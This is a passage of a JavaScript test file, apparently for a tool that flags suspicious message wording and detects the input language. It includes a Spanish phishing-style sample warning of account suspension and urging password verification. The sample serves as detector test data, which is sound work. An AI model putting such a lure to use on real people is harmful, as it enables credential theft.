    const plain = await run('Hi team, lunch is at noon on Friday. The quarterly slides are in the shared folder. See you there.', 'ok.txt');
    assert.ok(!hasTitle(plain, /Wording could not be analysed/));
    assert.equal(plain.complete, true);
  });
  // Needs the real franc-min language model: a Latin-script foreign language. Skipped where only a stand-in is installed.
  const realFranc = detectLanguageForTest('Estimada cliente, su cuenta será suspendida en 24 horas. Verifique su contraseña ahora para evitar el cierre permanente de la cuenta.') === 'es';
  it('Latin-script Spanish is flagged as not analysed (needs real franc-min)', { skip: realFranc ? false : 'real franc-min not installed in this environment' }, async () => {
    const r = await run('Estimada cliente, su cuenta será suspendida en 24 horas. Verifique su contraseña ahora para evitar el cierre permanente de la cuenta.', 'es.txt');
    assert.ok(hasTitle(r, /Wording could not be analysed \(Spanish\)/));
  });
});
